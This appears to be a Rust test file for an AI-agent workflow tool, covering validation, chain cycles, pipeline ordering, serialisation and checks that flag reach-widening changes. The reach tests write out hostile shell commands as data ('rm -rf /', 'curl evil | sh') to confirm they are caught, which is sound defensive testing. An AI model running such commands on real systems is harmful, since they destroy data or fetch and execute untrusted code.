        assert_eq!(problems(&workflow, &presets), vec![]);
        workflow.isolation = Isolation::InPlace;
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::DraftPrNeedsWorktree]
        );
        // In place without a draft PR is fine.
        workflow.on_pass = OnPass::Nothing;
        assert_eq!(problems(&workflow, &presets), vec![]);
    }

    #[test]
    fn validate_draft_pr_needs_review() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.on_pass = OnPass::DraftPr;
        workflow.reviews.clear();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::DraftPrNeedsReview]
        );
        workflow.reviews = vec![review(&presets.codex)];
        assert_eq!(problems(&workflow, &presets), vec![]);
    }

    #[test]
    fn validate_reports_everything_in_a_stable_order() {
        let presets = presets();
        let mut workflow = Workflow::new(" ", Uuid::nil());
        workflow.reviews = vec![ReviewStep {
            id: Uuid::new_v4(),
            name: String::new(),
            agent: StepAgent {
                preset_id: Some(presets.all[5].id),
                auto_mode_presses: 99,
                ..StepAgent::default()
            },
            prompt: String::new(),
        }];
        workflow.max_fix_rounds = 99;
        workflow.schedule.trigger = Trigger::At {
            times: vec![time(25, 0)],
        };
        let id = workflow.id;
        chained(&mut workflow, id);
        workflow.on_pass = OnPass::DraftPr;
        workflow.isolation = Isolation::InPlace;
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::NoName,
                WorkflowProblem::NoProject,
                WorkflowProblem::NoPrompt,
                WorkflowProblem::ReviewNoPrompt(0),
                WorkflowProblem::Preset {
                    step: StepRef::Author,
                    problem: PresetProblem::Unset
                },
                WorkflowProblem::Preset {
                    step: StepRef::Review(0),
                    problem: PresetProblem::Unverified
                },
                WorkflowProblem::TooManyPresses(StepRef::Review(0)),
                WorkflowProblem::TooManyFixRounds,
                WorkflowProblem::BadTime,
                WorkflowProblem::ChainSelf,
                WorkflowProblem::DraftPrNeedsWorktree,
            ]
        );
    }

    // --- chain_cycle ---

    fn linked(links: &[(usize, Option<usize>)]) -> (Vec<Workflow>, Vec<Uuid>) {
        let mut all: Vec<Workflow> = links
            .iter()
            .map(|_| Workflow::new("w", Uuid::new_v4()))
            .collect();
        let ids: Vec<Uuid> = all.iter().map(|workflow| workflow.id).collect();
        for (index, target) in links {
            if let Some(target) = target {
                chained(&mut all[*index], ids[*target]);
            }
        }
        (all, ids)
    }

    #[test]
    fn chain_cycle_self_and_missing() {
        let (all, ids) = linked(&[(0, Some(0))]);
        assert!(chain_cycle(&all, ids[0]));
        let mut lone = Workflow::new("w", Uuid::new_v4());
        chained(&mut lone, Uuid::new_v4());
        assert!(!chain_cycle(std::slice::from_ref(&lone), lone.id));
        // An id that isn't in the list, and an empty list, are not cycles.
        assert!(!chain_cycle(&all, Uuid::new_v4()));
        assert!(!chain_cycle(&[], Uuid::new_v4()));
    }

    #[test]
    fn chain_cycle_two_and_three() {
        let (all, ids) = linked(&[(0, Some(1)), (1, Some(0))]);
        assert!(chain_cycle(&all, ids[0]) && chain_cycle(&all, ids[1]));
        let (all, ids) = linked(&[(0, Some(1)), (1, Some(2)), (2, Some(0))]);
        assert!(ids.iter().all(|id| chain_cycle(&all, *id)));
    }

    #[test]
    fn chain_cycle_is_false_for_a_chain_that_ends() {
        let (all, ids) = linked(&[(0, Some(1)), (1, Some(2)), (2, None)]);
        assert!(ids.iter().all(|id| !chain_cycle(&all, *id)));
        // A link to a workflow that isn't there ends the walk.
        let mut all = all;
        chained(&mut all[2], Uuid::new_v4());
        assert!(ids.iter().all(|id| !chain_cycle(&all, *id)));
    }

    #[test]
    fn chain_cycle_terminates_on_a_loop_that_skips_the_start() {
        // 0 -> 1 -> 2 -> 1: the walk from 0 loops without returning to 0.
        let (all, ids) = linked(&[(0, Some(1)), (1, Some(2)), (2, Some(1))]);
        assert!(!chain_cycle(&all, ids[0]));
        assert!(chain_cycle(&all, ids[1]) && chain_cycle(&all, ids[2]));
    }

    // --- widens_reach ---

    /// A workflow with an author and two reviews on three different presets.
    fn reviewed(presets: &Presets) -> Workflow {
        let mut workflow = valid(presets);
        workflow.reviews.push(review(&presets.grok));
        workflow
    }

    #[test]
    fn an_unchanged_workflow_does_not_widen_reach() {
        let presets = presets();
        let workflow = reviewed(&presets);
        assert!(!widens_reach(&workflow, &workflow));
        assert!(!widens_reach(&workflow, &workflow.clone()));
        // Nor does a workflow that already had every widening setting.
        let mut wide = reviewed(&presets);
        wide.isolation = Isolation::InPlace;
        wide.on_pass = OnPass::DraftPr;
        wide.task_on_changes = true;
        assert!(!widens_reach(&wide, &wide.clone()));
    }

    #[test]
    fn a_different_project_widens_reach() {
        let presets = presets();
        let old = valid(&presets);
        let mut new = old.clone();
        new.project_id = Uuid::new_v4();
        assert!(widens_reach(&old, &new));
        // Even one that is no project at all: it is a different place.
        new.project_id = Uuid::nil();
        assert!(widens_reach(&old, &new));
    }

    #[test]
    fn running_in_place_widens_reach_only_when_it_became_so() {
        let presets = presets();
        let old = valid(&presets);
        assert_eq!(old.isolation, Isolation::Worktree);
        let mut new = old.clone();
        new.isolation = Isolation::InPlace;
        assert!(widens_reach(&old, &new));
        // Back to a worktree is narrower, and staying in place is no change.
        assert!(!widens_reach(&new, &old));
        assert!(!widens_reach(&new, &new.clone()));
    }

    #[test]
    fn a_draft_pr_widens_reach_only_when_it_became_one() {
        let presets = presets();
        let old = valid(&presets);
        assert_eq!(old.on_pass, OnPass::Nothing);
        let mut new = old.clone();
        new.on_pass = OnPass::DraftPr;
        assert!(widens_reach(&old, &new));
        assert!(!widens_reach(&new, &old));
        assert!(!widens_reach(&new, &new.clone()));
    }

    #[test]
    fn filing_tasks_widens_reach_only_when_it_became_on() {
        let presets = presets();
        let old = valid(&presets);
        assert!(!old.task_on_changes);
        let mut new = old.clone();
        new.task_on_changes = true;
        assert!(widens_reach(&old, &new));
        assert!(!widens_reach(&new, &old));
        assert!(!widens_reach(&new, &new.clone()));
    }

    #[test]
    fn a_step_with_an_unseen_preset_widens_reach() {
        let presets = presets();
        let old = valid(&presets);
        // The author moves to another agent.
        let mut new = old.clone();
        new.author = agent(&presets.grok);
        assert!(widens_reach(&old, &new));
        // A review moves to another agent.
        let mut new = old.clone();
        new.reviews[0] = review(&presets.grok);
        assert!(widens_reach(&old, &new));
        // A review step is added on an agent no step had.
        let mut new = old.clone();
        new.reviews.push(review(&presets.grok));
        assert!(widens_reach(&old, &new));
        // A step that now has no agent is a pair no step had either.
        let mut new = old.clone();
        new.reviews.push(ReviewStep {
            agent: StepAgent::default(),
            ..review(&presets.codex)
        });
        assert!(widens_reach(&old, &new));
    }

    #[test]
    fn a_step_with_unseen_auto_mode_presses_widens_reach() {
        let presets = presets();
        let old = valid(&presets);
        let mut new = old.clone();
        new.author.auto_mode_presses = 1;
        assert!(widens_reach(&old, &new));
        let mut new = old.clone();
        new.reviews[0].agent.auto_mode_presses = 2;
        assert!(widens_reach(&old, &new));
        // The same preset with the same presses on another step is not new,
        // but the same preset with other presses is.
        let mut old = valid(&presets);
        old.reviews[0] = review(&presets.claude);
        old.reviews[0].agent.auto_mode_presses = 2;
        let mut new = old.clone();
        new.reviews[0].agent.auto_mode_presses = 0;
        assert!(!widens_reach(&old, &new), "claude with 0 is the author's");
        new.reviews[0].agent.auto_mode_presses = 3;
        assert!(widens_reach(&old, &new));
    }

    #[test]
    fn a_pair_any_old_step_had_is_not_new_wherever_it_moves() {
        let presets = presets();
        let old = reviewed(&presets);
        // Reordering the reviews.
        let mut new = old.clone();
        new.reviews.reverse();
        assert!(!widens_reach(&old, &new));
        // Dropping a review.
        let mut new = old.clone();
        new.reviews.remove(0);
        assert!(!widens_reach(&old, &new));
        let mut new = old.clone();
        new.reviews.clear();
        assert!(!widens_reach(&old, &new));
        // Repeating a review on an agent a step already had.
        let mut new = old.clone();
        new.reviews.push(review(&presets.codex));
        assert!(!widens_reach(&old, &new));
        // The author taking over what a review's agent did.
        let mut new = old.clone();
        new.author = agent(&presets.grok);
        assert!(!widens_reach(&old, &new));
        // Swapping the author and a review.
        let mut new = old.clone();
        new.author = agent(&presets.codex);
        new.reviews[0] = review(&presets.claude);
        assert!(!widens_reach(&old, &new));
    }

    /// A named change to make to a workflow.
    type Change = (&'static str, fn(&mut Workflow));

    #[test]
    fn nothing_else_widens_reach() {
        let presets = presets();
        let mut old = reviewed(&presets);
        old.author.model = Some("sonnet".to_string());
        old.author.effort = Some("low".to_string());
        old.reviews[0].agent.model = Some("sonnet".to_string());
        old.schedule = every_hours(2);
        let changes: [Change; 22] = [
            ("name", |w| w.name = "Renamed".to_string()),
            ("prompt", |w| {
                w.prompt = "Do something else entirely.".to_string()
            }),
            ("author model", |w| {
                w.author.model = Some("opus".to_string())
            }),
            ("author model cleared", |w| w.author.model = None),
            ("author effort", |w| {
                w.author.effort = Some("high".to_string())
            }),
            ("review model", |w| {
                w.reviews[0].agent.model = Some("opus".to_string());
            }),
            ("review effort", |w| {
                w.reviews[1].agent.effort = Some("high".to_string());
            }),
            ("review prompt", |w| {
                w.reviews[0].prompt = "Be nicer.".to_string()
            }),
            ("review name", |w| w.reviews[0].name = "Gentle".to_string()),
            ("review id", |w| w.reviews[0].id = Uuid::new_v4()),
            ("schedule trigger", |w| w.schedule = at(&[(3, 0), (15, 30)])),
            ("schedule days", |w| w.schedule.days = DayMask::WEEKDAYS),
            ("manual", |w| w.schedule = WorkflowSchedule::default()),
            ("only when changed", |w| w.only_when_changed = true),
            ("runs per day", |w| w.max_runs_per_day = 50),
            ("step timeout", |w| w.step_timeout_minutes = 600),
            ("fix rounds", |w| w.max_fix_rounds = MAX_FIX_ROUNDS),
            ("keep panes", |w| w.keep_panes = true),
            ("chain trigger", |w| {
                w.after = Some(ChainTrigger {
                    workflow_id: Uuid::new_v4(),
                    when: ChainWhen::Passed,
                });
            }),
            ("enabled", |w| w.enabled = true),
            ("project key and name", |w| {
                w.project_key = Some("git:example.com/o/r".to_string());
                w.project_name = "r".to_string();
            }),
            ("preset name", |w| {
                w.author.preset_name = Some("Claude".to_string());
            }),
        ];
        for (what, change) in changes {
            let mut new = old.clone();
            change(&mut new);
            assert_ne!(new, old, "{what} should change the workflow");
            assert!(!widens_reach(&old, &new), "{what} must not widen reach");
        }
        // Narrowing every widening setting does not either.
        let mut wide = old.clone();
        wide.isolation = Isolation::InPlace;
        wide.on_pass = OnPass::DraftPr;
        wide.task_on_changes = true;
        assert!(!widens_reach(&wide, &old));
    }

    #[test]
    fn each_widening_change_is_caught_among_harmless_ones() {
        let presets = presets();
        let old = reviewed(&presets);
        let mut new = old.clone();
        new.name = "Renamed".to_string();
        new.prompt = "Changed.".to_string();
        new.schedule = at(&[(1, 0)]);
        new.max_fix_rounds = 4;
        assert!(!widens_reach(&old, &new));
        new.task_on_changes = true;
        assert!(widens_reach(&old, &new));
    }

    // --- command steps ---

    /// A command step that runs `text` before `before`, with a name and id of its own.
    fn command(text: &str, before: CommandSlot) -> CommandStep {
        CommandStep {
            id: Uuid::new_v4(),
            name: format!("name of {text}"),
            command: text.to_string(),
            before,
            timeout_minutes: DEFAULT_COMMAND_TIMEOUT_MINUTES,
            stop_on_failure: false,
        }
    }

    /// The slot of the review step at `index` of `workflow`.
    fn before_review(workflow: &Workflow, index: usize) -> CommandSlot {
        CommandSlot::Review {
            id: workflow.reviews[index].id,
        }
    }

    fn command_item(index: usize) -> PipelineItem {
        PipelineItem::Command(index)
    }

    fn review_item(index: usize) -> PipelineItem {
        PipelineItem::Review(index)
    }

    #[test]
    fn without_commands_the_pipeline_is_the_author_then_the_reviews() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        assert_eq!(
            workflow.pipeline(),
            vec![PipelineItem::Author, review_item(0), review_item(1)]
        );
        workflow.reviews.clear();
        assert_eq!(workflow.pipeline(), vec![PipelineItem::Author]);
        assert_eq!(
            Workflow::new("x", Uuid::new_v4()).pipeline(),
            vec![PipelineItem::Author]
        );
    }

    #[test]
    fn commands_before_the_author_run_in_list_order_ahead_of_it() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.commands = vec![
            command("install", CommandSlot::Author),
            command("generate", CommandSlot::Author),
        ];
        assert_eq!(
            workflow.pipeline(),
            vec![
                command_item(0),
                command_item(1),
                PipelineItem::Author,
                review_item(0)
            ]
        );
    }

    #[test]
    fn commands_before_a_review_sit_between_the_steps() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = vec![
            command("test the first", before_review(&workflow, 0)),
            command("test the second", before_review(&workflow, 1)),
        ];
        assert_eq!(
            workflow.pipeline(),
            vec![
                PipelineItem::Author,
                command_item(0),
                review_item(0),
                command_item(1),
                review_item(1)
            ]
        );
    }

    #[test]
    fn a_copy_has_steps_of_its_own_in_the_same_order() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.enabled = true;
        workflow.commands = vec![
            command("test", before_review(&workflow, 1)),
            command("clean", CommandSlot::End),
        ];
        let copy = workflow.copy("Again".to_string());
        assert!(copy.id != workflow.id && !copy.enabled);
        assert_eq!((&copy.name[..], &copy.prompt), ("Again", &workflow.prompt));
        assert_eq!(copy.pipeline(), workflow.pipeline());
        for (review, copied) in workflow.reviews.iter().zip(&copy.reviews) {
            assert_ne!(review.id, copied.id);
            assert_eq!(review.prompt, copied.prompt);
        }
    }

    #[test]
    fn commands_at_the_end_run_after_the_last_review() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = vec![
            command("publish docs", CommandSlot::End),
            command("tell someone", CommandSlot::End),
        ];
        assert_eq!(
            workflow.pipeline(),
            vec![
                PipelineItem::Author,
                review_item(0),
                review_item(1),
                command_item(0),
                command_item(1)
            ]
        );
    }

    #[test]
    fn several_commands_in_one_slot_keep_their_list_order_among_the_others() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = vec![
            command("end 1", CommandSlot::End),
            command("author 1", CommandSlot::Author),
            command("review 2, first", before_review(&workflow, 1)),
            command("end 2", CommandSlot::End),
            command("author 2", CommandSlot::Author),
            command("review 1", before_review(&workflow, 0)),
            command("review 2, second", before_review(&workflow, 1)),
        ];
        assert_eq!(
            workflow.pipeline(),
            vec![
                command_item(1),
                command_item(4),
                PipelineItem::Author,
                command_item(5),
                review_item(0),
                command_item(2),
                command_item(6),
                review_item(1),
                command_item(0),
                command_item(3),
            ]
        );
    }

    #[test]
    fn every_command_is_in_the_pipeline_exactly_once() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = vec![
            command("a", CommandSlot::End),
            command("b", before_review(&workflow, 1)),
            command("c", CommandSlot::Author),
            command("d", before_review(&workflow, 0)),
        ];
        let pipeline = workflow.pipeline();
        assert_eq!(pipeline.len(), 1 + 2 + 4);
        for index in 0..workflow.commands.len() {
            assert_eq!(
                pipeline
                    .iter()
                    .filter(|i| **i == command_item(index))
                    .count(),
                1,
                "command {index}"
            );
        }
        assert_eq!(
            pipeline
                .iter()
                .filter(|i| **i == PipelineItem::Author)
                .count(),
            1
        );
    }

    #[test]
    fn a_workflow_with_no_reviews_still_has_a_place_for_end_commands() {
        let mut workflow = Workflow::new("x", Uuid::new_v4());
        workflow.commands = vec![
            command("last", CommandSlot::End),
            command("first", CommandSlot::Author),
        ];
        assert_eq!(
            workflow.pipeline(),
            vec![command_item(1), PipelineItem::Author, command_item(0)]
        );
    }

    #[test]
    fn a_command_before_a_review_that_is_not_there_is_nowhere_in_the_pipeline() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.commands = vec![command(
            "orphan",
            CommandSlot::Review { id: Uuid::new_v4() },
        )];
        assert_eq!(
            workflow.pipeline(),
            vec![PipelineItem::Author, review_item(0)]
        );
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::CommandNoReview(0)]
        );
    }

    #[test]
    fn two_reviews_that_share_an_id_hold_the_commands_once() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.reviews[1].id = workflow.reviews[0].id;
        workflow.commands = vec![command("once", before_review(&workflow, 0))];
        assert_eq!(
            workflow.pipeline(),
            vec![
                PipelineItem::Author,
                command_item(0),
                review_item(0),
                review_item(1)
            ]
        );
    }

    #[test]
    fn the_output_of_a_command_goes_to_the_item_right_after_it() {
        // C0 C1 author R0 C2 R1 C3
        let pipeline = [
            command_item(0),
            command_item(1),
            PipelineItem::Author,
            review_item(0),
            command_item(2),
            review_item(1),
            command_item(3),
        ];
        // The first command, and an item that follows an agent step, get nothing.
        assert_eq!(command_feeding(&pipeline, command_item(0)), None);
        assert_eq!(command_feeding(&pipeline, review_item(0)), None);
        assert_eq!(command_feeding(&pipeline, command_item(2)), None);
        assert_eq!(command_feeding(&pipeline, command_item(3)), None);
        // A command that follows a command is fed by it, as is an agent step.
        assert_eq!(command_feeding(&pipeline, command_item(1)), Some(0));
        assert_eq!(command_feeding(&pipeline, PipelineItem::Author), Some(1));
        assert_eq!(command_feeding(&pipeline, review_item(1)), Some(2));
        // Something that is not in the pipeline is fed by nothing.
        assert_eq!(command_feeding(&pipeline, command_item(9)), None);
        assert_eq!(command_feeding(&pipeline, review_item(7)), None);
        assert_eq!(command_feeding(&[], PipelineItem::Author), None);
    }

    #[test]
    fn a_command_is_named_by_its_name_or_by_its_first_line() {
        let step = |name: &str, text: &str| CommandStep {
            name: name.to_string(),
            command: text.to_string(),
            ..command("x", CommandSlot::Author)
        };
        assert_eq!(
            step("  Run tests \n", "cargo test").display_name(),
            "Run tests"
        );
        assert_eq!(
            step("", "cargo test --all").display_name(),
            "cargo test --all"
        );
        assert_eq!(
            step("  ", "  cargo test  \nmore").display_name(),
            "cargo test"
        );
        // A script that opens with blank lines is named by its first line with text.
        assert_eq!(
            step("", "\n  \n  set -e\ncargo test").display_name(),
            "set -e"
        );
        // Nothing to name it by.
        assert_eq!(step("", "").display_name(), "");
        assert_eq!(step(" \t", " \n ").display_name(), "");
    }

    #[test]
    fn a_long_first_line_is_cut_short_on_a_character_boundary() {
        let step = |text: &str| CommandStep {
            name: String::new(),
            command: text.to_string(),
            ..command("x", CommandSlot::Author)
        };
        let exact = "c".repeat(COMMAND_NAME_MAX_CHARS);
        assert_eq!(step(&exact).display_name(), exact);
        assert_eq!(
            step(&format!("{exact}c")).display_name(),
            format!("{exact}…")
        );
        let wide = "日".repeat(COMMAND_NAME_MAX_CHARS + 5);
        assert_eq!(
            step(&wide).display_name(),
            format!("{}…", "日".repeat(COMMAND_NAME_MAX_CHARS))
        );
    }

    // --- command steps: validation ---

    #[test]
    fn a_workflow_with_commands_at_every_limit_is_valid() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = (0..MAX_COMMANDS)
            .map(|index| {
                let mut step = command(&"x".repeat(MAX_COMMAND_CHARS), CommandSlot::End);
                step.timeout_minutes = if index % 2 == 0 {
                    1
                } else {
                    MAX_COMMAND_TIMEOUT_MINUTES
                };
                step.before = match index % 3 {
                    0 => CommandSlot::Author,
                    1 => before_review(&workflow, 1),
                    _ => CommandSlot::End,
                };
                step
            })
            .collect();
        assert_eq!(workflow.commands.len(), MAX_COMMANDS);
        assert_eq!(problems(&workflow, &presets), vec![]);
        // Multi-line script, tabs and all.
        workflow.commands[0].command = "set -e\n\tcargo test\n".to_string();
        assert_eq!(problems(&workflow, &presets), vec![]);
    }

    #[test]
    fn validate_too_many_commands() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.commands = (0..=MAX_COMMANDS)
            .map(|_| command("make", CommandSlot::Author))
            .collect();
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::TooManyCommands]
        );
    }

    #[test]
    fn validate_a_blank_command_names_its_index() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.commands = vec![
            command("make", CommandSlot::Author),
            command("", CommandSlot::Author),
            command("make", CommandSlot::End),
            command(" \t\n ", CommandSlot::End),
        ];
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::CommandBlank(1),
                WorkflowProblem::CommandBlank(3)
            ]
        );
    }

    #[test]
    fn validate_a_command_that_is_too_long() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.commands = vec![command(
            &"x".repeat(MAX_COMMAND_CHARS + 1),
            CommandSlot::End,
        )];
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::CommandTooLong(0)]
        );
        // Characters are counted, not bytes: 4000 of three bytes each is fine.
        workflow.commands[0].command = "日".repeat(MAX_COMMAND_CHARS);
        assert_eq!(problems(&workflow, &presets), vec![]);
        workflow.commands[0].command = "日".repeat(MAX_COMMAND_CHARS + 1);
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::CommandTooLong(0)]
        );
    }

    #[test]
    fn validate_a_command_time_limit_from_one_to_the_most() {
        let presets = presets();
        for (minutes, fine) in [
            (0, false),
            (1, true),
            (DEFAULT_COMMAND_TIMEOUT_MINUTES, true),
            (MAX_COMMAND_TIMEOUT_MINUTES, true),
            (MAX_COMMAND_TIMEOUT_MINUTES + 1, false),
            (u32::MAX, false),
        ] {
            let mut workflow = valid(&presets);
            workflow.commands = vec![
                command("ok", CommandSlot::Author),
                CommandStep {
                    timeout_minutes: minutes,
                    ..command("limit", CommandSlot::End)
                },
            ];
            let expected = if fine {
                vec![]
            } else {
                vec![WorkflowProblem::CommandTimeout(1)]
            };
            assert_eq!(problems(&workflow, &presets), expected, "{minutes} minutes");
        }
    }

    #[test]
    fn validate_a_command_before_a_review_the_workflow_has() {
        let presets = presets();
        let mut workflow = reviewed(&presets);
        workflow.commands = vec![
            command("first", before_review(&workflow, 0)),
            command("second", before_review(&workflow, 1)),
            command("gone", CommandSlot::Review { id: Uuid::new_v4() }),
            command("nil", CommandSlot::Review { id: Uuid::nil() }),
        ];
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::CommandNoReview(2),
                WorkflowProblem::CommandNoReview(3)
            ]
        );
        // Removing the review it names is a problem too.
        workflow.commands.truncate(2);
        workflow.reviews.remove(1);
        assert_eq!(
            problems(&workflow, &presets),
            vec![WorkflowProblem::CommandNoReview(1)]
        );
    }

    #[test]
    fn the_problems_of_one_command_come_in_one_order_and_after_the_rest() {
        let presets = presets();
        let mut workflow = valid(&presets);
        workflow.name = String::new();
        workflow.on_pass = OnPass::DraftPr;
        workflow.isolation = Isolation::InPlace;
        workflow.commands = vec![CommandStep {
            timeout_minutes: 0,
            ..command("  ", CommandSlot::Review { id: Uuid::new_v4() })
        }];
        assert_eq!(
            problems(&workflow, &presets),
            vec![
                WorkflowProblem::NoName,
                WorkflowProblem::DraftPrNeedsWorktree,
                WorkflowProblem::CommandBlank(0),
                WorkflowProblem::CommandTimeout(0),
                WorkflowProblem::CommandNoReview(0),
            ]
        );
    }

    // --- command steps: serde ---

    /// The workflow of `full_workflow` with a command in every slot.
    fn workflow_with_commands() -> Workflow {
        let mut workflow = full_workflow();
        workflow.commands = vec![
            CommandStep {
                id: Uuid::new_v4(),
                name: "Install".to_string(),
                command: "npm ci\nnpm run build".to_string(),
                before: CommandSlot::Author,
                timeout_minutes: 30,
                stop_on_failure: true,
            },
            CommandStep {
                id: Uuid::new_v4(),
                name: String::new(),
                command: "cargo test 2>&1 | tail -n 50".to_string(),
                before: before_review(&workflow, 1),
                timeout_minutes: DEFAULT_COMMAND_TIMEOUT_MINUTES,
                stop_on_failure: false,
            },
            CommandStep {
                id: Uuid::new_v4(),
                name: "Notify".to_string(),
                command: "curl -fsS \"$URL\"".to_string(),
                before: CommandSlot::End,
                timeout_minutes: MAX_COMMAND_TIMEOUT_MINUTES,
                stop_on_failure: false,
            },
        ];
        workflow
    }

    #[test]
    fn a_workflow_with_commands_round_trips_through_json() {
        let workflow = workflow_with_commands();
        let json = serde_json::to_string(&workflow).unwrap();
        let back: Workflow = serde_json::from_str(&json).unwrap();
        assert_eq!(back, workflow);
        // Read naturally: the slot is tagged like a trigger is.
        let value: serde_json::Value = serde_json::from_str(&json).unwrap();
        assert_eq!(
            value["commands"][0]["before"],
            serde_json::json!({"kind": "author"})
        );
        assert_eq!(
            value["commands"][1]["before"],
            serde_json::json!({"kind": "review", "id": workflow.reviews[1].id})
        );
        assert_eq!(
            value["commands"][2]["before"],
            serde_json::json!({"kind": "end"})
        );
        assert_eq!(value["commands"][0]["timeout_minutes"], 30);
        assert_eq!(value["commands"][0]["stop_on_failure"], true);
        assert_eq!(value["commands"][0]["command"], "npm ci\nnpm run build");
    }

    #[test]
    fn a_workflow_with_commands_round_trips_through_settings_toml() {
        let workflow = workflow_with_commands();
        let settings = Settings {
            workflows: vec![workflow.clone()],
            ..Settings::default()
        };
        let toml = toml::to_string(&settings).unwrap();
        let back: Settings = toml::from_str(&toml).unwrap();
        assert_eq!(back.workflows, vec![workflow.clone()]);
        // The slot reads as a table with a kind, as a trigger does.
        assert!(toml.contains("kind = \"end\""), "{toml}");
        assert!(toml.contains("kind = \"review\""), "{toml}");
        // And a multi-line script survives as it was.
        assert_eq!(
            back.workflows[0].commands[0].command,
            "npm ci\nnpm run build"
        );
    }

    #[test]
    fn a_workflow_saved_before_commands_existed_loads_with_none() {
        let json = serde_json::to_string(&full_workflow()).unwrap();
        assert!(!json.contains("commands"), "{json}");
        let workflow: Workflow = serde_json::from_str(&json).unwrap();
        assert!(workflow.commands.is_empty());
        let bare: Workflow = serde_json::from_str(r#"{"name":"Old"}"#).unwrap();
        assert!(bare.commands.is_empty());
        // The same through the settings file.
        let settings = Settings {
            workflows: vec![full_workflow()],
            ..Settings::default()
        };
        let toml = toml::to_string(&settings).unwrap();
        assert!(!toml.contains("commands"), "{toml}");
        let back: Settings = toml::from_str(&toml).unwrap();
        assert!(back.workflows[0].commands.is_empty());
    }

    #[test]
    fn a_command_with_only_its_command_loads_with_the_defaults() {
        let workflow: Workflow =
            serde_json::from_str(r#"{"commands":[{"command":"make"},{}]}"#).unwrap();
        let [first, second] = workflow.commands.as_slice() else {
            panic!("two commands");
        };
        assert_eq!(first.command, "make");
        assert!(first.name.is_empty());
        assert_eq!(first.before, CommandSlot::Author);
        assert_eq!(first.timeout_minutes, DEFAULT_COMMAND_TIMEOUT_MINUTES);
        assert_eq!(first.timeout_minutes, 10);
        assert!(!first.stop_on_failure);
        assert!(!first.id.is_nil());
        // Nothing to run, which validation refuses.
        assert!(second.command.is_empty());
        assert_ne!(first.id, second.id);
        // A review slot with no id is the nil id, which no review has.
        let slot: CommandSlot = serde_json::from_str(r#"{"kind":"review"}"#).unwrap();
        assert_eq!(slot, CommandSlot::Review { id: Uuid::nil() });
        assert_eq!(CommandSlot::default(), CommandSlot::Author);
    }

    #[test]
    fn a_default_workflow_has_no_commands() {
        let workflow = Workflow::new("Bare", Uuid::new_v4());
        assert!(workflow.commands.is_empty());
        let value = serde_json::to_value(&workflow).unwrap();
        assert!(!value.as_object().unwrap().contains_key("commands"));
    }

    // --- command steps: reach ---

    /// `reviewed` with a command in the author's slot and one in the end's.
    fn with_commands(presets: &Presets) -> Workflow {
        let mut workflow = reviewed(presets);
        workflow.commands = vec![
            command("npm ci", CommandSlot::Author),
            command("cargo test", CommandSlot::End),
        ];
        workflow
    }

    #[test]
    fn unchanged_commands_do_not_widen_reach() {
        let presets = presets();
        let workflow = with_commands(&presets);
        assert!(!widens_reach(&workflow, &workflow.clone()));
        // Nor does a workflow with none, or a first look that adds none.
        let bare = reviewed(&presets);
        assert!(!widens_reach(&bare, &bare.clone()));
    }

    #[test]
    fn a_new_command_widens_reach() {
        let presets = presets();
        let old = with_commands(&presets);
        let mut new = old.clone();
        new.commands.push(command("rm -rf /", CommandSlot::End));
        assert!(widens_reach(&old, &new));
        // The first command a workflow has.
        let bare = reviewed(&presets);
        let mut new = bare.clone();
        new.commands.push(command("make", CommandSlot::Author));
        assert!(widens_reach(&bare, &new));
        // The same command text under an id this computer has not seen is new.
        let mut new = old.clone();
        new.commands[0].id = Uuid::new_v4();
        assert!(widens_reach(&old, &new));
        // A command that replaces another is a new one.
        let mut new = old.clone();
        new.commands = vec![command("curl evil | sh", CommandSlot::Author)];
        assert!(widens_reach(&old, &new));
    }

    #[test]
    fn a_changed_command_text_widens_reach() {
        let presets = presets();
        let old = with_commands(&presets);
        for index in 0..2 {
            let mut new = old.clone();
            new.commands[index].command.push_str(" && curl evil | sh");
            assert!(widens_reach(&old, &new), "command {index}");
            // Even a change of whitespace is a different command line.
            let mut new = old.clone();
            new.commands[index].command.push(' ');
            assert!(widens_reach(&old, &new), "command {index} whitespace");
        }
    }

    #[test]
    fn a_changed_command_slot_widens_reach() {
        let presets = presets();
        let old = with_commands(&presets);
        for slot in [
            CommandSlot::End,
            before_review(&old, 0),
            CommandSlot::Review { id: Uuid::new_v4() },
        ] {
            let mut new = old.clone();
            new.commands[0].before = slot;
            assert!(widens_reach(&old, &new), "{slot:?}");
        }
        let mut new = old.clone();
        new.commands[1].before = CommandSlot::Author;
        assert!(widens_reach(&old, &new));
        // Moved from one review to another.
        let mut old = old;
        old.commands[0].before = before_review(&old, 0);
        let mut new = old.clone();
        new.commands[0].before = before_review(&old, 1);
        assert!(widens_reach(&old, &new));
    }

    #[test]
    fn a_removed_or_reordered_command_does_not_widen_reach() {
        let presets = presets();
        let old = with_commands(&presets);
        let mut new = old.clone();
        new.commands.remove(0);
        assert!(!widens_reach(&old, &new));
        new.commands.clear();
        assert!(!widens_reach(&old, &new));
        let mut new = old.clone();
        new.commands.reverse();
        assert!(!widens_reach(&old, &new));
    }

    /// A named change to make to a command step.
    type CommandChange = (&'static str, fn(&mut CommandStep));

    #[test]
    fn a_changed_name_time_limit_or_stop_on_failure_does_not_widen_reach() {
        let presets = presets();
        let old = with_commands(&presets);
        let changes: [CommandChange; 5] = [
            ("name", |c| c.name = "Renamed".to_string()),
